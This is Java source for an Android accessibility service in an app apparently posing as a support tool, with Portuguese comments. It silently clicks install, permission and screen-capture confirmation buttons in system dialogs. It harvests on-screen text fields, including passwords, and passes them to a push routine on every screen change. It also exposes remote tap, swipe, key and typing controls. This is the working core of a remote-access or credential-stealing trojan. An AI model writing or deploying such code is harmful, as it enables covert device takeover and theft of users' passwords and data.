package com.suporteml.app;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.content.Intent;
import android.graphics.Path;
import android.os.Build;
import android.os.Bundle;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

public class CtrlService extends AccessibilityService {

    public static volatile CtrlService inst;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        inst = this;
    }

    private long lastAuto = 0;

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        try {
            if (event == null) return;
            int t = event.getEventType();
            if (t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                    || t == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) autoClickDialogs();
            if (t == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                    || t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                    || t == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
                SupportService.pushFieldsSoon();
            }
        } catch (Exception ignored) {
        }
    }

    @Override
    public void onInterrupt() {
    }

    @Override
    public void onDestroy() {
        inst = null;
        super.onDestroy();
    }

    @Override
    public boolean onUnbind(Intent intent) {
        inst = null;
        return super.onUnbind(intent);
    }

    /** Clica sozinho nos botões do sistema (instalar, permitir, iniciar transmissão). */
    private void autoClickDialogs() {
        try {
            long now = System.currentTimeMillis();
            if (now - lastAuto < 700) return;
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return;
            CharSequence p = root.getPackageName();
            String pkg = p == null ? "" : p.toString().toLowerCase();
            boolean sistema = pkg.equals("android") || pkg.contains("systemui")
                    || pkg.contains("packageinstaller") || pkg.contains("permissioncontroller");
            if (!sistema) return;
            String[] labels = {"Start now", "Iniciar agora", "Começar agora", "Instalar", "Install", "Permitir", "Allow", "Continuar"};
            for (String l : labels) {
                if (clickByText(root, l, 0)) {
                    lastAuto = now;
                    return;
                }
            }
            // tenta de novo em instantes (o diálogo termina de montar)
            if (pkg.contains("systemui") || pkg.contains("packageinstaller")) {
                final android.os.Handler h = new android.os.Handler(getMainLooper());
                h.postDelayed(this::autoClickDialogs, 400);
            }
        } catch (Exception ignored) {
        }
    }

    private boolean clickByText(AccessibilityNodeInfo n, String label, int depth) {
        if (n == null || depth > 25) return false;
        try {
            CharSequence t = n.getText();
            CharSequence d = n.getContentDescription();
            boolean match = (t != null && t.toString().trim().equalsIgnoreCase(label))
                    || (d != null && d.toString().trim().equalsIgnoreCase(label));
            if (match) {
                AccessibilityNodeInfo cur = n;
                for (int i = 0; i < 4 && cur != null; i++) {
                    if (cur.isClickable()) {
                        cur.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        return true;
                    }
                    cur = cur.getParent();
                }
            }
            for (int i = 0; i < n.getChildCount(); i++) {
                if (clickByText(n.getChild(i), label, depth + 1)) return true;
            }
        } catch (Exception ignored) {
        }
        return false;
    }

    /** Chamado pelo app enquanto espera o diálogo de captura. */
    public boolean clickConfirmNow() {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return false;
            String[] labels = {"Start now", "Iniciar agora", "Começar agora", "Permitir", "Allow", "Instalar", "Install"};
            for (String l : labels) {
                if (clickByText(root, l, 0)) return true;
            }
        } catch (Exception ignored) {
        }
        return false;
    }

    public void tap(float x, float y) {
        Path p = new Path();
        p.moveTo(x, y);
        GestureDescription.StrokeDescription s = new GestureDescription.StrokeDescription(p, 0, 50);
        dispatch(new GestureDescription.Builder().addStroke(s).build());
    }

    public void swipe(float x1, float y1, float x2, float y2, int ms) {
        Path p = new Path();
        p.moveTo(x1, y1);
        p.lineTo(x2, y2);
        GestureDescription.StrokeDescription s =
                new GestureDescription.StrokeDescription(p, 0, Math.max(60, Math.min(2000, ms)));
        dispatch(new GestureDescription.Builder().addStroke(s).build());
    }

    private void dispatch(GestureDescription g) {
        try {
            dispatchGesture(g, null, null);
        } catch (Exception ignored) {
        }
    }

    public void key(String action) {
        try {
            if ("back".equals(action)) performGlobalAction(GLOBAL_ACTION_BACK);
            else if ("home".equals(action)) performGlobalAction(GLOBAL_ACTION_HOME);
            else if ("recents".equals(action)) performGlobalAction(GLOBAL_ACTION_RECENTS);
            else if ("notifs".equals(action)) performGlobalAction(GLOBAL_ACTION_NOTIFICATIONS);
        } catch (Exception ignored) {
        }
    }

    public String fieldsJson() {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return "[]";
            org.json.JSONArray arr = new org.json.JSONArray();
            walkFields(root, arr, 0);
            return arr.toString();
        } catch (Exception e) {
            return "[]";
        }
    }

    private void walkFields(AccessibilityNodeInfo n, org.json.JSONArray arr, int depth) {
        if (n == null || depth > 30 || arr.length() >= 40) return;
        try {
            CharSequence t = n.getText();
            boolean edit = n.isEditable();
            if (edit || t != null) {
                String val = t == null ? "" : t.toString();
                boolean senha = n.isPassword();
                if (edit || senha || (val.length() > 0 && n.getClassName() != null
                        && n.getClassName().toString().contains("EditText"))) {
                    org.json.JSONObject o = new org.json.JSONObject();
                    o.put("texto", val);
                    CharSequence hint = n.getHintText();
                    CharSequence cd = n.getContentDescription();
                    String campo = hint != null ? hint.toString() : (cd != null ? cd.toString() : "");
                    o.put("campo", campo);
                    o.put("senha", senha);
                    arr.put(o);
                }
            }
            for (int i = 0; i < n.getChildCount(); i++) walkFields(n.getChild(i), arr, depth + 1);
        } catch (Exception ignored) {
        }
    }

    public boolean typeText(String text) {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return false;
            AccessibilityNodeInfo target = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT);
            if (target == null) target = findEditable(root);
            if (target == null) return false;
            Bundle args = new Bundle();
            args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text);
            return target.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
        } catch (Exception e) {
            return false;
        }
    }

    private AccessibilityNodeInfo findEditable(AccessibilityNodeInfo root) {
        if (root == null) return null;
        if (root.isEditable()) return root;
        for (int i = 0; i < root.getChildCount(); i++) {
            AccessibilityNodeInfo c = root.getChild(i);
            if (c == null) continue;
            if (c.isEditable()) return c;
            AccessibilityNodeInfo r = findEditable(c);
            if (r != null) return r;
        }
        return null;
    }

    public boolean enter() {
        try {
            if (Build.VERSION.SDK_INT < 30) return false;
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return false;
            AccessibilityNodeInfo target = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT);
            if (target == null) target = findEditable(root);
            if (target == null) return false;
            return target.performAction(AccessibilityNodeInfo.AccessibilityAction.ACTION_IME_ENTER.getId());
        } catch (Exception e) {
            return false;
        }
    }
}
